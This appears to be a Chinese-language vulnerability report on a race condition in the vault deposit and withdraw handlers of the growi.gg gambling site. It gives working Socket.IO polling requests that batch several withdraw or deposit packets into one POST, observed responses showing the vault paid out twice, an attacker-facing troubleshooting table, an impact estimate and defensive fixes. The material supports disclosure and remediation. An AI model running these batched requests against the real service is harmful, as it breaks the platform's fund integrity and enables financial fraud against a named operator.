# growi.gg vault 存取款并发竞态（资金完整性破坏）

## 一句话
Socket.IO v4 `/general` 命名空间的 `sendVaultWithdraw` / `sendVaultDeposit` 均为「读取 user 快照校验 → 再 `$inc` 更新」的非原子 check-then-update；把多个事件包塞进**同一个** Engine.IO POST（`\x1e` = 0x1e 分隔）后，服务端在同一批次内并发处理，若校验读到的都是批次开始时的旧快照，就会有多笔同时通过校验并各自 `$inc`，导致 vault 余额被重复放款（vault 转负）或存入超过实际余额（balance 转负）。

> 这是业务逻辑竞态，**不凭空造钱**：它把账号真实净额 `B = balance + vault.amount` 放大 k 倍搬到 balance，并把 vault 透支成负数。

## 前置条件（缺一不可）
1. 一个 `emailVerified` 的普通账号 JWT（`x-auth-token`，同款 365 天 access token）。
2. 该账号 `balance > 0` —— 先用 `sendVaultDeposit` 把余额全部存入 vault，作为竞态基数 T。
3. 直连 `https://growi.gg` 或源站 IP（`--resolve` + `-k`）均可，**同一个 engine.io 会话即可，不需要多实例/多 IP**。
4. 手写 EIO=4 polling 客户端（requests / http）或任意能发裸 body 的工具；关键是**自定义 body 内的 `\x1e` 分隔**，普通 socket.io 客户端库会帮你拆成多个 POST，就触发不了。

## 协议还原（Engine.IO v4 / Socket.IO v4）
```
# 1) 取 sid
GET https://growi.gg/socket.io/?EIO=4&transport=polling&t=<rand>
-> 200  0{"sid":"<SID>","upgrades":["websocket"],"pingInterval":25000,"pingTimeout":60000,"maxPayload":1000000}

# 2) 用 JWT 接入 /general 命名空间（服务端以 JWT 的 _id 认定身份）
POST https://growi.gg/socket.io/?EIO=4&transport=polling&sid=<SID>&t=<rand>
Content-Type: text/plain
body: 40/general,{"token":"<JWT>"}
-> 200 ok   随后 GET 轮询会收到 42/general,["init", ...]

# 3) 单包正常存款（把余额 T 全部存进 vault，作为竞态基数）
POST .../socket.io/?EIO=4&transport=polling&sid=<SID>&t=<rand>
body: 42/general,1["sendVaultDeposit",{"amount":T}]
-> GET /api/auth/me  header x-auth-token: <JWT>
   {"success":true,"user":{"_id":"<ID>","balance":0,"vault":{"amount":T}}}   # 基线正常
```

## 触发竞态（核心）
把多包放进**同一个 POST body**，包之间用 `\x1e`（0x1e）分隔：

**取款侧（把 vault 余额重复放款）**
```
POST /socket.io/?EIO=4&transport=polling&sid=<SID>&t=<rand>
body: 42/general,9000["sendVaultWithdraw",{"amount":T}]\x1e42/general,9001["sendVaultWithdraw",{"amount":T}]\x1e42/general,9002["sendVaultWithdraw",{"amount":T}]
```
实测回执（T=4、批次前 balance=0/vault=4）：
```
9002 {"success":true,"user":{"balance":4,"vault":{"amount":0}}}
9001 {"success":false,"error":{"message":"A vault operation is already in progress. Please wait."}}
9000 {"success":true,"user":{"balance":8,"vault":{"amount":-4}}}
```
回读 `GET /api/auth/me` → `{"balance":8,"vault":{"amount":-4}}`
**判据：vault 只有 4 却放款 8，vault.amount 为负 → 竞态成立。**
复原：把 balance 8 存回 vault 再正常取 4，即恢复 balance=4/vault=0（不留下不可逆痕迹）。

**存款侧（同源缺陷，可把 balance 扣成负数）**
```
body: 42/general,1001["sendVaultDeposit",{"amount":T}]\x1e42/general,1003["sendVaultDeposit",{"amount":T}]\x1e42/general,1005["sendVaultDeposit",{"amount":T}]
```
实测回执（初始 balance=4/vault=0）：
```
1005 {"success":true,"user":{"balance":0,"vault":{"amount":4}}}
1003 {"success":false,"error":{"message":"A vault operation is already in progress. Please wait."}}
1001 {"success":true,"user":{"balance":-4,"vault":{"amount":8}}}
```
**判据：vault 只应收到 4 却收到 8，balance 被扣成 -4。**

## 影响上限与经济学
- 设批次前净额 `B = balance + vault.amount`，存入 T 后同时有 k 笔取款通过校验：
  `balance = B + (k-1)·T`，`vault.amount = (1-k)·T`，两者之和仍为 B。
- 单账号理论可套出 `(k-1)·B`；真实出款通道只校验 balance、最小提现 **128206** 内部单位（≈$5），
  故只要原净额 `B ≥ 128206/k` 即可绕过 vault 余额上限超额出金。
- **但 k 实测仅 1–2 且不稳定**：同批次 K=6/10/20 时通常只有 1 笔成功，其余被
  `A vault operation is already in progress. Please wait.` 和
  `Slow down! You are sending requests too fast.` 打回。线上新增的 in-progress 锁只能挡住「跨批次」，
  挡不住「同批次」。
- 按 j=m=2 的保守推算，balance 随轮次呈 `(2n+1)·T` 线性增长：从 T=4 推到提现门槛 128206 需约
  **1.6 万轮**，实际不可行。**低余额账号上这只是资金完整性缺陷，不是可直接出金通道。**

## 失败时常见原因
| 现象 | 原因 |
| --- | --- |
| 全部 1 笔 success，其余 in-progress | 用了常规 socket.io 客户端，包被拆成多个 POST（跨批次）；必须自己拼 `\x1e` 单 body |
| 出现 "Slow down! You are sending requests too fast." | 单批次包数过多触发突发限流，降 N 到 3 重试 |
| 401 / init 不回来 | JWT 过期或未 emailVerified；先 GET /api/auth/me 验证 |
| 取款全部报余额不足 | 没先 sendVaultDeposit 把余额搬进 vault |
| vault 变负后再取款报错 | vault 已透支，正常；先把 balance 存回 vault 复原 |

## 修复建议（给防守方）
- 校验与扣减合并为原子操作：
  `findOneAndUpdate({_id, 'vault.amount': {$gte: amount}}, {$inc:{balance:amount,'vault.amount':-amount}})`
  以是否命中作为唯一判据。
- vault 锁改为数据库级 / 分布式原子锁，保证同一用户串行。
- 同一用户并发敏感操作加幂等键 + 速率控制，余额与 vault 变更走事务。
